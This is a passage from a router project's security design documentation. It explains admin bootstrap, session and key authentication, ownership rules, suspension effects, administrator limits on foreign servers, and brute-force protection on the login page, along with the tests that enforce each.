On an empty database the router bootstraps an admin account. If no password is supplied it
**generates** one. That generated password is:

* printed **once to the console** so the operator can sign in, and
* **never written to the structured JSON logs** — the log event carries only the username and
  a note, not the secret.

To avoid the console banner entirely (headless deploys), seed a password instead:

```bash
export BUNCHA_AI_BOOTSTRAP_ADMIN_USERNAME=admin
export BUNCHA_AI_BOOTSTRAP_ADMIN_PASSWORD='a-strong-password'
# or seed data/config.yaml -> admin: {username, password}
```

Set `BUNCHA_AI_BOOTSTRAP_PRINT_PASSWORD=false` to suppress the console print while still
using a generated password (you would then recover it by resetting it from another admin).

**A bad seed is refused, not inserted (#246).** Whoever writes `BUNCHA_AI_BOOTSTRAP_ADMIN_*` or the
`admin:` block in `data/config.yaml` can write it wrong, and until this rule bootstrap inserted the
row unchecked — producing an admin whose username breaks the public model-id namespace (`ops/beta`
makes that account's profiles address as `ops/beta/fast`, which no client can resolve), or one with
a one-character password. Bootstrap now applies the same rule every other account-creating path
applies (`account_rules.validate_username_password`: the slug charset plus the #237 minimums, 5 and
8) and **fails closed** — nothing is created, and the startup error names the offending key and the
minimum it broke:

```text
first-boot bootstrap refused to create the admin: BUNCHA_AI_BOOTSTRAP_ADMIN_USERNAME: Letters,
numbers, dot, dash, or underscore only — no spaces or slashes. Nothing was created; fix the named
key and start the router again.
```

The blast radius is one boot: bootstrap only runs when the user table is empty, so this can never
stop an instance that is already running. The rejection is logged as `bootstrap_admin_rejected` with
the username and the reason — never the password (§5).

Log in immediately after first boot and change the password.

---

## 4. Authentication and authorization

The model behind the bullets below — the four mechanisms, their lifetimes, revocation, and the
recovery path for a lost credential — is in [`authentication.md`](authentication.md).

* `/v1` requires a client key: `Authorization: Bearer sk-lr-…` or, on either door,
  `x-api-key: sk-lr-…` (#163) — Bearer keeps precedence when both are present. A missing
  credential is `401` `missing_key`, an unknown/revoked/disabled one is `401` `invalid_api_key`;
  the shape of that answer depends on the door (§9). The realtime socket re-checks the key on each
  turn, so revoking a key closes a socket that was already upgraded.
* The admin **REST** API (`/admin/api/v1/…`) authenticates with a session cookie or an
  `lr-admin-…` Bearer token. It is state-changing-by-verb (POST/PUT/DELETE) and carries no CSRF
  field — its bodies are documents an agent builds, not forms — so what stops a cross-site write is
  the origin floor in `admin/origin_guard.py` (#964), described in §10.
* The admin **server-rendered** pages use a double-submit CSRF token (`lr_csrf` cookie plus a
  hidden form field) on every mutating form.
* **Signing out: this browser, or every browser (#966, #1021).** The top-bar **Sign out**
  (`/logout`) clears this browser's cookie and writes nothing server-side; a copied `lr_session` stays
  valid until its 12 h expiry or an account-wide revocation. The Profile page's **Sign out all
  browsers** button stamps `user.sessions_invalidated_at` — the same cut-off a password change uses
  (#276) — so every cookie issued before the click is refused from its next request, including a
  copied one. The other account-wide revocations are a password change (#276), a deletion (#292), a
  raised session epoch (#247), or a rotated `session_secret`. There is deliberately no server-side
  session table / per-device list (#1021 rejected option C).
* Ownership is enforced on servers, keys, and profiles: a non-admin only sees and edits their
  own resources. An administrator editing a server they do **not** own is bounded the other way:
  they may reduce it, never re-point or re-credential it, and every accepted change is recorded
  for its owner (#243 — see the subsection below).
* **Sharing a server makes it routable, not readable** (#206). `analytics.sees_server_detail()`
  (owner-or-admin) is the read-side of that write rule: a grantee keeps the server's id, name and
  health status, and keeps the enable flag with the badge's two words (`enabled`,
  `disabled_by_guard`, `guard_reason`, and the `disable_label` / `disable_note` the pages render,
  #348) — a machine you are routing to is a machine you must be able to see is out of rotation, and
  that badge was already on its card. They get `null` for how it is connected (`connect_mode`), its
  capacity, live queue, served model, EWMAs, owner and every windowed aggregate — `null`, never `0`,
  so an unknown load cannot read as an idle engine. Foreign rows on the Servers page lose their model
  load state, context length, capabilities, cost and speed, their error log, and the degraded
  retry time (`#194`: a grantee sees that an engine is unreachable, not when its owner's next
  probe runs).
* **A routing-blacklist entry does not name a server its viewer cannot see** (#962). Exclusions are
  created by `server_id` over REST, and the caller's own list resolved that id's name unconditionally,
  so walking 1, 2, 3… read back the name of any machine in the fleet — a name #206 withholds, because a
  server name is the prefix of every public model id on it. Both readers of an entry (the REST rows and
  the Profile page's table) now go through `analytics.server_is_visible()`, the single-row form of the
  fleet rule the Analytics and Servers pages already use: own it, it is shared with everybody, or a
  specific grant names this account. A withheld name is `null` on the API and `server #<id>` on the
  page, and an entry pointing at a deleted server keeps its name for the owner and loses it for
  everybody else. #1017 (amending #691's target rule) restricts server targets to servers the caller
  can see: `POST /blacklist` and the Profile page's by-name form refuse an invisible target the same
  way they refuse a missing one (`404` / the same sentence), so ids cannot confirm existence; entries
  written before the change still follow the withholding rule above. The owner half is unchanged: a
  username is still named, because #645 publishes usernames to every signed-in account.
* **The last active administrator cannot be removed by a race (#967).** §10.4's lockout guard counted
  the active administrators and then applied the change, so two administrators demoting each other at the
  same moment both read the same count and both writes landed — measured on two admin rows and two
  sessions with one await point between the read and the write, that left **zero** active administrators,
  a deployment nobody can administer, on the file-backed WAL database as well as on an in-memory one.
  `admin/last_admin_guard.py` makes the count part of the statement that writes: one `UPDATE` whose
  `WHERE` clause carries it as a subquery, so SQLite decides "does an administrator survive this?" while
  holding the write lock, and zero rows affected is the refusal. The reservation writes the row's own
  current value — it takes the lock and answers the count, it does not change anything, so the door still
  performs its own mutation — and a lock timeout answers the same refusal rather than a `500` about the
  database. The Profile page's hint about the erasure control keeps the plain count, because a render must
  not take the write lock (#294).
* **Other tenants' identities are not shared with a server owner** (#206). A server owner's
  analytics window includes the traffic other accounts caused on their servers — that is their
  load — but those rows read **another user** / **another user's key** with no `user_id`/`key_id`,
  and the aggregate tables report only how many distinct accounts or keys they cover. `client_ip`
  is deliberately kept: it identifies a network source to diagnose, not an account (#25).
* **The Dashboard names identities because it lists only the viewer's own rows** (#679). Its Recent
  activity table now prints the account and the key behind each attempt, which is the same
  information the request log carries. It is safe here for a reason of its own: the page's scope is
  the viewer's account (`user_id == viewer`), not the servers they own, so no stranger's row can be
  in the list and there is nothing to mask. That is why the table renders through the one row shape
  the log and the detail page use — if that scope ever widens to the request log's, the mask arrives
  with it rather than having to be remembered on this page. An administrator passes no scope and
  reads every name (#194).
* **The Leaderboard is the one page carved out of that withholding** (#645, ruled 2026-12-10).
  `GET /leaderboard` ranks accounts **by name** for every signed-in account, fleet-wide rather than
  the viewer's own corner: usernames on the two account boards (by usage, and by contributed — what
  their machines served, #812), other accounts' server labels and key labels
  on the servers and keys boards — the very identities this issue closes everywhere else. The
  maintainer ruled the ranking is worth the exposure on the reading that a fleet here is colleagues on
  one deployment rather than tenants who do not trust each other, and recorded it on #645 rather than
  letting it be inferred from the code.
  The ranked bars #990 added to the top of each board disclose nothing beyond that ruling: a bar is
  drawn for an entry the table underneath already lists, and carries that row's name and figure as
  text, so a viewer who cannot see a name in the table cannot see it in the graph either.
  Consent is **opt-out, not opt-in**: an account is listed until it checks *Hide me from the
  leaderboard* on its Profile page, which removes its user row, the servers it owns and the keys it
  issued from all five boards together, across every window — the boards read the request log live
  and keep no snapshot, so opting out also unwrites you from historical windows. On the contributed
  board the flag hides the account's own machines even for traffic they served for other accounts;
  it does not subtract the account's traffic from another account's machine, because the promise is
  the account's row, servers and keys hidden — not its traffic unwritten from someone else's total
  (#812's ruling). Nothing else this
  issue decided moves for it: `sees_server_detail()` still gates per-server detail, foreign request
  rows still read **another user** / **another user's key**, and withheld fields still come back
  `null`, never `0`. The accuracy half #645 left open is closed by #651 (ruled 2026-12-13): the page
  is labelled for what it ranks — the heading reads **Leaderboard of ranked accounts**, not the fleet —
  and **nothing on the page tells a reader that hiding happens**. A neutral line ("accounts that opted
  out are not ranked here") and a count of them were both rejected: either one is information about the
  very accounts the opt-out exists to protect, so a reader who has not opted out learns nothing about
  who is absent, and an opted-out reader sees a board that simply does not mention them. The only
  opt-out sentence on the page is the flash an opted-out account reads about *itself*, and the control
  stays on Profile.

### Every route is censused, not assumed (#674)

The security review (#105) and the auth review (#107) each read the route table once, and for a month
afterwards nothing in the suite said the same thing again: a handler added later that takes no
`Depends(require_user)` and never checks `user is None` is a **public** route, and only a person
reading the diff would notice. `tests/test_route_authz_census.py` is that read, kept permanent. It
walks the whole app — including the routers `include_router` wraps, which a walk of `app.routes` alone
misses — sorts every route into `admin`, `user`, `optional` (the handler decides), or public, and fails
unless each one is authenticated or named in a public allowlist **with the reason it is public**. The
allowlist is checked both ways, so an unlisted route fails and an entry for a route that has since gone
fails too.

What it holds today: the admin REST surface has no route without an account behind it; a table of the
routes the policy says are admin-only (settings, another account's rows, the secrets, config
export/import, the global sign-out, the day summaries and the database rewrite) must still carry
`require_admin`, and the surfaces an owner needs must not; every `/v1` door answers an anonymous
request `401 authentication_error` rather than routing it; and driving every GET route with no cookie
produces a `200` only on the ten paths that answer a stranger today — the landing page (#45), sign-in,
sign-up, the machine-readable contract and its two renderers, the two probes, and `/static` — plus the
disclosure file once a contact is configured. `/logout` is public too but is a POST, and the assertion
drives GETs only. A path that is public by configuration rather than by structure is listed separately,
because asserting a `200` for `/.well-known/security.txt` would be asserting the router publishes a
disclosure nobody wrote.

### Every object-id route is driven by its owner and by a stranger (#674)

`require_user` says the caller has an account; it does not say the account owns the object in the
path. That second half is a line of handler code on every `{id}` route, and the auth review (#107)
read it once. `tests/test_cross_account_refusal.py` reads it now, from a table
(`tests/cross_account_sweep.py`) that lists **every** route addressing an object by id and is not
admin-only, and drives each row twice against the same row: once by its owner, once by a signed-in
stranger who owns nothing of the sort.

Both sides are the point. A stranger's `404` proves nothing if the owner cannot reach the route
either, and it proves nothing if the row was never going to change — so every body in the table is one
that *would* mutate the row, and all twelve watched rows are read back afterwards to show nothing moved
and the owner's edit trail did not grow.

What the refusal says is part of the assertion, not incidental. A stranger gets the same *"no such
object"* an owner gets for a row that does not exist (#141: a foreign object must not be
distinguishable from a missing one), except on the virtual models, which have always answered
*"not yours"* (403), and on model capacity, which answers #83's *"No live server offers this model"*
— true of the caller, and worded so it cannot name the account that does offer it. Pages refuse with
their own redirect and an error flash (#229), never a page of JSON. Eight rows are the pages an
ordinary account is refused by **role** rather than by ownership (`/users/…`, `/settings/reset/…`); the
table marks them, and the owner's own attempt is asserted to carry the role sentence.

The census and the sweep are tied together: `test_the_sweep_and_the_census_agree_on_what_has_an_object_id`
fails if an `{id}` route exists that the sweep does not drive, or if the sweep drives a route that has
gone or has become admin-only. That is the completeness rule, so a new handler cannot arrive without
its ownership check being tested.

### A build string is an operator-only fact (#464)

Which commit a router was built from is a **specific** fact about a running service, and a specific fact is
what a targeted exploit is selected with. So the identity of the build is served to an administrator and
kept off every anonymous surface — the maintainer's ruling on 2026-12-13: *I want the router version on
admin only endpoint. I don't want it too obvious to an attack what version is running.*

What that rule holds in place, and what the tests keep in place:

- `GET /admin/api/v1/build` (admin-only) is the only route that names the commit, the image tag, the Actions
  run, or the build time. `GET /healthz` and `GET /readyz` answer a status word and nothing else, and
  `/openapi.json` keeps the coarse product version, which is a schema version rather than a revision.
- A build string stays out of error bodies. §9's envelope and #312's refusal text name what a caller needs
  to retry with, never which build refused them: the same reasoning that keeps a refusal from naming another
  tenant's machine state covers a version number, because both are facts about the service rather than about
  the request.
- The identity is **written by the builder**, not claimed at runtime: the publish job passes its own checkout
  SHA and tag to the image build, which bakes them into a file the app reads. That is what makes it worth
  checking a deploy against. A value a process guesses at startup — from a product version, or from a
  previous build's digest — is not an identity, so the absence is reported instead: `source: "unknown"` with
  the literal `unknown git` in the display field.
- Because the disclosure is deliberate, `tests/test_build_identity.py` asserts the anonymous silence as well
  as the authenticated answer. A future change that puts a version or a sha on `/healthz` — reasonable-
  looking, and the obvious thing to reach for when a deployment is hard to identify — has to delete an
  assertion that says why not first.

`docs/deployment.md` § *Build identity* is the operator's version of the same page: the three
surfaces, what each may say, and how to stamp a build this project did not publish.

### What suspending an account stops, and what it does not (#292)

An administrator deactivating somebody's account (`PATCH /admin/api/v1/users/{id}` with
`{"is_active": false}`, or the Users page toggle) used to mean two things at once: the account
could not sign in, and every one of its servers had `enabled = False` written on it (#142, "no
user, no server"). That coupled a routing consequence to a lockout, and neither half survived
review — the account lost all recourse over hardware it owns, and a reactivation could not tell a
server its owner had switched off from one the suspension had switched off.

So a suspension is now a **gate on live account state**, never a write to the fleet
(`auth/account_state.py` is the single predicate, `account_may_route`). What it stops:

| Stopped | Where enforced |
|---|---|
| Routing to any server the account owns — its own, and every grantee's | `proxy/eligibility.inactive_owner_ids`, one query per request; `is_live`/`_is_live` take an explicit `owner_active` so no caller can default a parked server to live |
| Its client keys authenticating on `/v1` | `auth/keys.py` (bounded by the ≤60 s cache window above) |
| Creating a server, minting a client key, creating a virtual model, minting an admin API token, regenerating a tunnel credential, enabling a server, adding a notification channel, adding a routing exclusion | `auth/deps.require_active_account` on the REST routes, `_refuse_suspended_write` on the panel forms (#956 added the two Profile doors that had the REST gate and not the page one, including *Send a test*, which dials the stored target); `admin/cascade.owner_account_active` keeps the enable guard. Revoking stays open on every credential, including `DELETE /admin/api/v1/tokens/{id}` (#356) — a parked account keeps the levers that reduce its exposure |
| The health cycle probing or re-probing its engines, and `POST /servers/{id}/refresh` | `monitor/health.py` skips the server **without advancing the offline backoff** (#32 — a suspension says nothing about the machine), `proxy/discovery.discover_server` returns before dialling, and both surfaces answer `403` rather than `502`/unreachable |
| A model hosted only on a parked fleet | `403 owner_disabled` (§9) with no `Retry-After`: retrying cannot change an account's state. A model with at least one genuinely retryable host still answers `503` `model_unavailable` (#64's "retrying is honest" rule) |
| Its administrative authority — every door that lets one account act on another's objects | `auth/account_state.admin_authority_holds`, read by `require_admin`, `_require_admin_page` **and every owner-or-admin helper and fleet-wide scope** (`#944`, see below). Safe because the last-active-admin guard means an active administrator always exists (§10.4) |

**Authority is suspended on every door, not only the administrator's one (#944).** `require_admin`
refused a deactivated account from the start, but most owner-or-admin routes authenticate with
`require_user` — which answers identity, not state — and then decide with the raw flag:

```python
if server is None or (server.owner_id != user.id and not user.is_admin):   # admin/servers.py
```

A suspended administrator therefore kept a working cookie or bearer token and kept another account's
servers, client keys, virtual models, model params, capabilities and costs, fleet-wide analytics and
the request ledger. Every one of those decisions now asks `admin_authority_holds(user)` — 75 call sites
across the admin modules — so the question has one answer. The amendment (#944, comment 29261) caught
the last four that still read the flag: the Model Costs page's scope, the Model Params listing's scope,
the single-row gate behind `/model-params/{row_id}` and its `/copy` and `/apply` doors, and the
virtual-pool page's `KeyPrincipal`. The last of those reads nothing in admission today —
`proxy/eligibility.authorized_servers` widens a caller through share scope, grants and privacy mode,
never through that field — so it is consistency rather than a new refusal, and
`tests/test_deactivated_admin_cross_account.py` says so at the source rather than claiming an effect
it cannot measure. The panel renders the same rule once, as
`admin_view`, computed in `render()` and read by 28 template branches, so a page cannot offer "All
tokens", an owner column, or an edit control on someone else's machine that the route behind it refuses.
Two things are deliberately **not** changed by this: the Profile page still shows the account its
**admin** tag, because that reports the flag the account carries rather than what it currently grants,
and the page's own deactivation line says an administrator has to restore it; and revoking/removing stays
open on every credential and owned object (#356, #1010), including `DELETE /admin/api/v1/channels/{id}`,
which takes `require_user` so a parked account can silence its own outbound webhook.
`tests/test_deactivated_admin_cross_account.py`
pins the refusals, that nothing is written behind a refusal, that listings and analytics become
own-scope, that the account still manages what it owns, and that an active administrator is unaffected.

What it does **not** stop, because an admin flipping one flag must not strip someone of control
over their own machines:
* Signing in. The login gate checks `deleted_at`, not `is_active` — a **deleted** account is
  credential-inert, a suspended one is not. Every page about the account's own objects still works
  (Servers, Keys, Virtual, Params, Costs, Profile), with a banner naming what the suspension stops.
* Editing what it owns: servers, model availability, generation params, share scope, display names.
  Also hiding, disabling, revoking and deleting — the levers that *reduce* exposure stay available,
  including revoking a tunnel token an agent still holds, removing a notification channel on either
  door (#1010), and deleting its own account (#294).
* Anything on the server rows. Nothing is written, so **reactivating restores routing for exactly
  the servers its owner had enabled** and leaves the ones they switched off off (#194's rule: an
  enable is its owner's decision). Enabling a server while its owner is still suspended stays
  refused — otherwise whoever suspended the account could keep its fleet running through the switch.
* Its admin API tokens resolving for non-administrative routes, and its request history and
  statistics.

An account cannot lift its own suspension: only an active administrator clears `is_active`.
Reactivating stamps #276's session cut-off, because a session may have been signed in *during* the
suspension and must not carry on unnoticed afterwards.

A suspension that stops somebody's fleet has the blast radius of revoking a tunnel token, so it
follows #243's answer D like #288's revocation does: an `accountedit` row naming the actor and
counting what stopped, plus one `account_disabled` notification to the affected owner naming its
key and server counts and the servers that were shared with other accounts — one event per account,
not one per grantee. `kind` on the row says which act it was (`account_disabled`,
`account_enabled`, `credential_revocation`), and a row written before that column existed reads
"act not recorded" rather than being guessed at (#66). A reactivation announces itself the same way
(`account_enabled`), because a fleet that starts answering again with no action in front of it is
otherwise invisible to its owner.

### An administrator's authority over someone else's server (#243)

An admin account can register, edit and delete any server, so "admin" must not mean "may operate
another person's inference host as their own". The rule, enforced identically on the REST API, the
settings form and the bulk config import (`admin/server_authority.py`):

- **Credentials are the owner's.** `engine_url`, the stored engine API key (setting *or* clearing it)
  and minting a tunnel token (`regenerate-token`) answer `403` to a non-owner. A token mint is the
  sharpest one: it invalidates the token the owner's agent is authenticating with, drops their live
  connection, and hands the Docker command for their machine to somebody else. `revoke` is the
  admin's lever for stopping a server instead — it invalidates the credential and creates none.
- **What the cluster asks of the machine is monotonic-down.** An admin may lower a foreign server's
  concurrency, move it down the `fast → auto → slow` preference scale, turn single-model mode on,
  close the nested-router gate (#139), hide its models, disable it, and delete it. They may not do
  any of those in the other direction: raising a cap, preferring a node, admitting more models at
  once, opening the gate, or making a hidden model routable all spend someone else's hardware on
  someone else's decision. The refusal names every offending field and writes nothing at all, rather
  than applying the half it likes.
- **Restoring a backup is the one documented exception to that, and it must be declared** (#286):
  `POST /admin/api/v1/config?restore=true` re-applies a config document across the owner boundary — it
  raises a foreign server's concurrency, reveals hidden models, opens the nested-router gate, prefers a
  node, and writes prices this section otherwise reserves for the server's owner. The reason is the use
  case: a config document is what an operator re-applies after breaking a configuration, and they need
  the request history, users and keys to survive it — which a full database restore cannot offer, since
  it rolls all three back (#287). A restore that could only *lower* a foreign server would leave the
  broken half of the fleet broken, so the maintainer's answer is a flag rather than a loosened rule. It
  lifts those two rules and nothing else: no engine URL and no engine key (#243 A above), no tunnel
  token minted or cleared on an update, no widened share scope (#141), and no posture loosening — it
  does not imply `?acknowledge_posture=true` (#279), so an operator who means both says both. It is a
  query parameter rather than a document field, so the permission never travels inside the artifact it
  overrides. It is reachable from the MCP tool as well (#320), and that is safe for the same reason
  the REST route is: **the whole-fleet config route is admin-only**, so an operator token gets 403
  over either transport and exposing the parameter to an agent grants nothing its token already lacks.
  #336 added a bulk route for ordinary accounts, `POST /admin/api/v1/config/account`, and it keeps the
  same property from the other side: it never accepts a restore at all — it can only reach the
  caller's own rows, so there is no boundary there to cross, and asking for one reports
  `restore_skipped` rather than moving anything.
  And it is loud: every foreign row it writes records itself as `config_restore` (#285) so
  the owner's trail reads "restored from a config document" rather than an unexplained raise, notifies
  that owner, and appears in the response's `restore_rows` beside one `config_import_restore_applied`
  log line naming the actor, the foreign servers and the price rows.
- **A protocol pin is nobody's to set on a foreign engine** (#192, #239): the set is what the engine's
  own probe reports, and pinning a dialect it does not speak produces failures charged to its owner.
- **Every accepted foreign edit leaves a record.** Who, when, and what in plain sentences
  (`"max concurrent 8 to 3"`, `"hid 2 model(s): …"`), stored in a `serveredit` row with the actor's
  username copied so a later rename or account deletion cannot rewrite history; no credential or
  token is ever stored in it. Each row also names the **surface** the write arrived on — `rest`,
  `web`, `config_import` or `config_restore` (#285, and #286 for the restore), or `cascade` for a
  tombstone that came from deleting the server's owner (#299) — because the same verb is
  reachable from more than one of them
  (revoke, delete and a forced re-probe all exist on both the API and the panel), and "an admin
  revoked its tunnel token" is a different story depending on which. `record_edit` requires the value
  and refuses one outside that vocabulary, so the column cannot drift into free text; rows written
  before #285 keep `NULL` and are read as "source not recorded" rather than guessed at (#66's
  discipline). `GET /admin/api/v1/servers/{id}/edits` reads the trail (owner-or-admin, newest first,
  tombstones included), `GET /servers/{id}/edits` renders it as a page for the owner — a viewer who
  is not owner-or-admin gets "Server not found." rather than an empty trail, since an empty trail
  would say "nothing happened" — the owner's server card prints the newest change with its surface
  and links to that page, and `server_edited_by_admin` notifies the owner while
  `notify_server_edit_enabled` is on. Revocation, disable, a forced model re-probe, a name roll and
  delete are recorded too — those are admin levers an owner cannot otherwise see. An owner editing
  their own server writes no row, and switching the notification off hides the notice but never the
  record. The card's line is **dismissable** (#978): `POST /servers/{id}/edits/dismiss` stamps
  `server.edits_acknowledged_at` and the card stops showing an edit at or before that instant. A stamp
  is a cutoff, not a deletion — the trail page, the REST door and the trail after a tombstone read
  every row whatever the stamp says — and the next foreign edit is later than it, so the alert returns
  by itself: this is acknowledgement, not a mute. Owner only, not owner-or-admin, because an
  administrator clearing a notice addressed to someone else would hide it before that person read it.
- **Names stay the operator's** (`name`, `display_name`), because a fleet is identified by its names —
  with the same slug and collision checks, and with the rename recorded: it changes the
  `<server>/<model>` ids clients address.
- **Per-model writes answer separately, and all three leave a record.** A generation default (#150) and
  a capability overlay (#64) stay owner-or-admin: an administrator may retune someone's model or declare
  a tag on it. The overlay is the closer call — a declared tag outranks the engine's own answer and a
  door's observation in routing precedence, so it decides whether that machine is a candidate at all —
  and #273 (2026-10-31) settled it for the argument that some writes legitimately cross the owner
  boundary, a backup restore above all, so the control is a visible record rather than a refusal that
  would make a restore impossible. A price is the opposite case (#243's "A, strict"): owner-only to
  write, refused to an admin, because a price decides what a routed request is charged. All three record
  an accepted foreign write with the model named in the sentence, and the bulk config import does the
  same as the REST routes — a foreign price entry is skipped, a foreign capability entry lands and
  produces the trail line as if it had been declared by hand (#273).
- **A field the actor echoes back is not a touch.** An agent that reads a foreign server and PATCHes
  the same values back keeps working, and the settings form an admin sees for a foreign server shows
  the owner-only settings as **read-only controls** (#671): the engine URL with its stored value, and
  the single-model / residency / nested-router boxes reflecting their stored state, each rendered
  `disabled` with a line saying the setting is the owner's. The engine key is the one exception and
  stays prose — *stored* or *none set*, never a field — because a disabled password box would render
  empty whatever the key is. Showing the values changes no permission: the form's `full_settings`
  marker is still absent on a foreign card, a disabled control does not submit, and a hand-crafted
  POST naming any of them is refused by `foreign_edit_refusal` before anything is written. A
  **grantee** — an account a server is merely shared with — still gets no settings form at all, since
  #206 withholds the configuration from them and a disabled input would print its value.

- **Notification channels are the one object an administrator cannot reach at all (#683).** Every
  surface above is owner-**or**-admin; `notify_channel` rows are owner-only, and no handler on that
  surface reads `is_admin`. The maintainer ruled it 2026-12-20 (comment 27451) on the argument that a
  notification preference is a personal preference rather than a shared resource — *"I see no reason an
  admin should change a users notification preferences"* — which reverses the recommendation that #141
  apply here. It holds both ways: an administrator cannot add a channel to somebody else's account, and
  cannot quiet one already there. An id naming a foreign channel answers `404`, the same answer an
  unknown id gets, so an attempt cannot even confirm that the id belongs to someone; no listing route
  reads another account's channels either, and no admin page shows them. `admin/channels.py` states the
  override where an implementer would otherwise reach for the usual helper.

The audit trail is a *notification and record*, not a permission system: it exists so an owner finds
out afterwards, and so an operator's decision is reconstructable. What an admin may not do is refused
before the write, not reported after it.

**Benchmarking a foreign server is allowed and announced (#1038).** An administrator may press
`POST /servers/{id}/benchmark` on a machine they do not own — an absent owner's machine still needs
measuring — but #243's record-and-announce shape applies: each accepted foreign press writes a durable
`serveredit` row naming the actor and the model, the owner receives a `server_edited_by_admin`
notification batched to at most one per server per rolling 24 hours, and the owner's server card shows
the requester's username beside the latest benchmark. The existing guards (409 busy, 429 daily bound,
403 deactivated owner) are unchanged.

### Failed sign-ins on the admin panel (#244)

The panel is the control plane: one guessed password buys server registration, engine credentials
and every shared model. `POST /login` is therefore guarded by `admin/login_guard.py`, in two halves,
both **on by default** (a guard that ships off protects nobody) and both runtime-editable so an
incident can be tightened without a restart:

| Setting | Default | What it does |
| --- | --- | --- |
| `login_fail_threshold` | `3` | Failed sign-ins against one username, inside the window below, that start a delay. The username is the **folded** name (#677): `Alice`, `alice` and `ALICE` spend one budget, so rotating case is not a way around the delay. |
| `login_fail_window_s` | `900` (15 min) | How far back failures are counted; older ones drop out. |
| `login_backoff_max_s` | `60` | Ceiling on the delay. `0` turns the delay off. |
| `login_ip_limit_per_min` | `60` | Attempts per minute from one source address, across all usernames. `0` turns it off. |

**Per-username delay — the primary control.** Past the threshold, each further attempt against that
username is answered only after a delay: one second at the threshold, then **doubling** per extra
failure, capped at `login_backoff_max_s`. The wait happens *before* the credential check, so it costs
the attacker wall-clock time rather than merely arriving late.

| Failed attempts against one username | Delay before the answer |
| --- | --- |
| 3 (at the threshold) | 1 s |
| 4 | 2 s |
| 5 | 4 s |
| 6 | 8 s |
| 7 | 16 s |
| 8 | 32 s |
| 9 and beyond | 60 s (`login_backoff_max_s`) |

The threshold is 3 rather than a larger number because the panel is the control plane: a delay that
starts at the fourth guess is the point of the guard. It stays runtime-editable, so an operator who
finds 3 too twitchy raises it from the Settings page without a restart. Exponential growth is safe
here precisely because the penalty is a **wait and not a ban**: it is deliberately **not a lockout** —
the delay ages out with the window, a correct sign-in clears the username, and an admin can clear it
explicitly. A panel where a guessed password can lock the operator out is a denial-of-service surface,
not a defence.

**Per-address cap — coarse, on top.** A token bucket per source address bounds the work an attempt
costs (a database read plus a password-hash verification) and stops a run that sprays many different
usernames, where the per-username delay would never engage. A **successful** sign-in refunds its
token, so an office behind one NAT or one proxy exit is never punished; only failures cost. Excess is
answered `429` with `Retry-After`.

Both halves read the address through `net.client_ip`, so they follow the same trust rule (#443):
`X-Forwarded-For` is read only when the connection came from an address in `trusted_proxy_cidrs`, and
then from the right end of the chain, so a forged header buys no fresh bucket. An address the router
cannot work out shares one bucket rather than getting a free one. State
is process-local and bounded, so a run across many usernames or addresses cannot grow the guard
itself. The bound has **two axes** (#957):

* **How many keys** each store holds — the LRU cap, plus idle pruning for buckets. The two
  storm-cooldown maps now take that same cap as the stores beside them; an evicted cooldown means that
  username or address notifies again on its next crossing, which is a duplicate event rather than an
  open door.
* **How long one key is.** `/login` is a public form, so its username field arrives at 64 KiB (#448)
  with no length check of its own, and a cap on entries alone would leave the bytes per entry to
  whoever posts the form. `admin/login_guard.py::_guard_key` caps the folded name at
  `names.MAX_NAME_LEN` (120 — the `maxlength` every other typed-name input declares), and the capped
  key is what the backoff, the Users page's guard table, the `login_storm` event and its log line all
  read. A spray of oversized names therefore cannot grow the guard by the field cap times the entry
  cap, and cannot put a 64 KiB string into a log line or onto the notification bus.

The same 120-character ceiling is now enforced at every account, server and virtual-pool create/rename
door (#1014), with the guard's key cap remaining the backstop for an oversized `/login` submission.
A name longer than 120 characters is refused before it can be stored; sign-in with an existing
shorter name is unaffected, and two names sharing a 120-character prefix would still share one guard
key — the cost worth paying for a bound that holds.

**Single process is part of the guarantee.** Guard state, and the `/v1` rate limiter too, are
per-process dictionaries: N workers multiply the attempts an attacker gets by N, and the same applies
to `rate_limit_per_key_per_min` and the per-address buckets, so a multi-worker run weakens every guard
in this section silently rather than loudly. `docs/deployment.md` keeps the service at one replica for
the same reason SQLite is single-writer. Making these limits correct across workers needs shared state
(external store, or sticky routing to one process), which is deliberately not built — this project is
expected to stay single-process for some time.

One residual, stated rather than hidden: the address bucket is charged before the credential check, so
an address that has already spent it is answered `429` even for the correct password until the bucket
refills — at most a minute, and only for someone flooding their own address. The generous default is
what keeps that unreachable in practice; an operator who is refused can wait the `Retry-After` out.

**The credential check costs the same whatever it answers (#261).** argon2 is the work an attempt pays,
and the route used to skip it when no user row matched — so `/login` answered an absent username 14–15×
faster than a present one, which is a username oracle independent of the throttle: the bucket bounds how
fast the list can be built, not whether it can be built. A name with no row is now verified against a
decoy hash (`security.verify_login_password()`), and a disabled row is verified against its own hash
before being refused, so absent, disabled and wrong-password attempts cost the same. The decoy password
is random, never compared against anything, and its value is public — the cost is the mechanism, not a
secret. A stored hash this hasher cannot read pays the decoy cost too, rather than answering cheaply.

**That cost is paid off the event loop (#398).** At these parameters one verify is about 44 ms and one hash
about 49 ms of work inside the argon2 C extension, and every route handler in this build is `async def`, so
a synchronous call pays it on the loop that admits inference traffic and relays every stream already in
flight — measured at roughly 2.6 requests' worth of the router's whole per-request CPU budget for a single
login attempt, and a flood of wrong passwords costs the attacker nothing on the engine side. The password
primitives now run through `asyncio.to_thread`, which is genuinely parallel here because the extension
releases the GIL: 16 verifies serial measured 178 ms against 397 ms across 4 threads — memory-bandwidth
contention from four simultaneous 64 MiB scrubs, which is the signature of real concurrency rather than of
serialization. Because that work is bandwidth-bound rather than core-bound, **at most three run at once**:
unbounded concurrency makes every sign-in slower, the operator's included, so a flood now queues instead of
multiplying. The constant-cost rule above is untouched — the decoy arm still runs, it runs on a worker
thread.

**Failed attempts are visible, not just logged.** Past the threshold the router emits `login_storm` on
the notification bus — one event per username per ten minutes, carrying the username and the count,
never the password or the address (gated by `notify_login_storm_enabled`). The Users page lists every
username with failures in the current window, its count, what the next attempt would wait, and a
**clear** control per row plus one for all rows. That panel is admin-only: the sign-in page never shows
it, because a guard that reports which usernames it hit is an enumeration oracle.

**What is not covered.** Username enumeration through sign-up: the form still answers differently for a
name that already exists. That answer is ruled rather than open (#452): the message an applicant needs
is worth more than the enumeration risk, because on a deployment that approves accounts by hand — the
default, per #451 — a stranger cannot reach "active account" with it, and where registration is open it
is a name-existence oracle and nothing more. What the ticket changed is the **reach** of that oracle:
the throttle in front of it is the control, and the deployment-wide budget in the section below is the
half of it a run cannot move by changing source address.
The admin REST surface needs no throttle — `lr-admin-…` tokens are 256-bit random. What it does need
bounding is the door that asks for the **password** again: a request holding somebody's session cookie
or admin token is authenticated, and on the three routes that re-verify the current password that
credential buys a new password, or an erasure — which is #954's section below.
